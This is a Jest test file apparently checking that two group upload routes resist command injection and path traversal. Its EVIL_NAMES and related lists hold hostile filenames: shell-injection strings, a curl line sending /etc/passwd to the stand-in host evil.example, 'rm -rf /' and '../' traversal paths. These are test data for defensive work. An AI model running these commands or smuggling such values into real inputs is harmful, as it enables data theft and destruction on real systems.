/**
 * The two upload routes: no attacker-controlled text reaches a shell (child_process is mocked and must stay
 * unused), and the file lands under the requested group's own upload directory under a sanitised name.
 */
jest.mock('tangy-log', () => ({ log: { info () {}, warn () {}, error () {} }, clog () {} }))
jest.mock('child_process')
// The routes capture `require('fs').promises` at module load, so the mock has to exist before
// they are required — a per-test reassignment of fs.promises would come too late.
jest.mock('fs', () => {
  const promises = {
    mkdir: jest.fn(),
    rename: jest.fn(),
    copyFile: jest.fn(),
    unlink: jest.fn(),
    access: jest.fn()
  }
  return { promises }
})
jest.mock('md5-file')

const childProcess = require('child_process')
const fs = require('fs')
const md5File = require('md5-file')

const mediaUpload = require('./group-media-upload.js')
const clientUpload = require('./group-client-upload.js')

function mockRes () {
  return {
    statusCode: 200,
    statusMessage: '',
    body: undefined,
    status (c) { this.statusCode = c; return this },
    type () { return this },
    send (b) { this.body = b; return this }
  }
}

beforeEach(() => {
  jest.clearAllMocks()
  fs.promises.mkdir.mockResolvedValue(undefined)
  fs.promises.rename.mockResolvedValue(undefined)
  fs.promises.copyFile.mockResolvedValue(undefined)
  fs.promises.unlink.mockResolvedValue(undefined)
  fs.promises.access.mockResolvedValue(undefined)
  md5File.mockResolvedValue('THEMD5')
})

// Every path the code could have used to reach a shell.
function shellWasUsed () {
  return ['exec', 'execSync', 'spawn', 'spawnSync', 'execFile', 'execFileSync']
    .filter(fn => childProcess[fn] && childProcess[fn].mock && childProcess[fn].mock.calls.length > 0)
}

// Wherever the implementation writes, it must be one of these. Separators are normalised because
// path.join uses backslashes on the machine the tests run on and forward slashes in production.
function destinations () {
  const out = []
  for (const call of fs.promises.mkdir.mock.calls) { out.push(String(call[0])) }
  for (const call of fs.promises.rename.mock.calls) { out.push(String(call[1])) }
  for (const call of fs.promises.copyFile.mock.calls) { out.push(String(call[1])) }
  return out.map(p => p.split('\\').join('/'))
}

const EVIL_NAMES = [
  'x; touch /tmp/pwned.txt',
  'a`id`.png',
  'a$(id).png',
  'a && curl http://evil.example/$(cat /etc/passwd)',
  'a|tee /tmp/x.png',
  '../../../../tangerine/client/index.html',
  'a\nrm -rf /.png'
]

// Finding 125: the media allow-list refuses these before anything is written (no allowed
// extension once reduced to a basename), so the write test runs the same attacks on a .png.
const REFUSED_NAMES = [
  'a && curl http://evil.example/$(cat /etc/passwd)',
  '../../../../tangerine/client/index.html',
  'a\nrm -rf /.png'
]
const WRITTEN_NAMES = EVIL_NAMES.filter(n => !REFUSED_NAMES.includes(n)).concat([
  'a && curl http://evil.example/$(cat /etc/passwd).png',
  '../../../../tangerine/client/x.png',
  'a\nrm -rf x.png'
])

describe.each([
  ['media-upload', mediaUpload, 'media'],
  ['client-media-upload', clientUpload, 'client-uploads']
])('POST /app/:group/%s', (label, handler, dirName) => {
  const req = (group, originalname) => ({
    params: { group },
    body: { md5: 'THEMD5' },
    files: [{ path: '/tmp/upload-tmp-1', originalname }]
  })

  it.each(EVIL_NAMES)('never hands the filename %p to a shell', async (name) => {
    const res = mockRes()
    await handler(req('group-demo', name), res)
    expect(shellWasUsed()).toEqual([])
  })

  it.each(REFUSED_NAMES)('refuses %p with 400 and writes nothing', async (name) => {
    const res = mockRes()
    await handler(req('group-demo', name), res)
    expect(res.statusCode).toBe(400)
    expect(fs.promises.rename).not.toHaveBeenCalled()
    expect(fs.promises.copyFile).not.toHaveBeenCalled()
  })

  it.each(WRITTEN_NAMES)('writes %p under the group directory with a sanitised name', async (name) => {
    const res = mockRes()
    await handler(req('group-demo', name), res)
    const dests = destinations().filter(d => d.includes(dirName))
    expect(dests.length).toBeGreaterThan(0)
    for (const d of dests) {
      expect(d).toContain('/groups/group-demo/')
      expect(d).not.toMatch(/[;&|`$()<>\n\r]/)
      expect(d).not.toContain('..')
    }
  })

  it('refuses a group segment that tries to traverse out of the content directory', async () => {
    const res = mockRes()
    await handler(req('../../../etc', 'ok.png'), res)
    expect(res.statusCode).toBe(400)
    expect(shellWasUsed()).toEqual([])
    expect(destinations().filter(d => d.includes('/etc/'))).toEqual([])
  })

  it('refuses a group segment carrying shell metacharacters', async () => {
    const res = mockRes()
    await handler(req('group-demo; touch /tmp/pwned', 'ok.png'), res)
    expect(res.statusCode).toBe(400)
    expect(shellWasUsed()).toEqual([])
  })

  it('accepts an ordinary upload and answers 200', async () => {
    const res = mockRes()
    await handler(req('group-demo', 'photo.jpg'), res)
    expect(res.statusCode).toBe(200)
    expect(destinations().some(d => d.includes('photo.jpg'))).toBe(true)
  })
})

describe('client upload MD5 gate', () => {
  it('still rejects a mismatched MD5 before writing anything', async () => {
    md5File.mockResolvedValue('SOMETHING-ELSE')
    const res = mockRes()
    await clientUpload({
      params: { group: 'group-demo' },
      body: { md5: 'THEMD5' },
      files: [{ path: '/tmp/upload-tmp-1', originalname: 'photo.jpg' }]
    }, res)
    expect(res.statusCode).toBe(400)
    expect(destinations().some(d => d.includes('photo.jpg'))).toBe(false)
  })
})
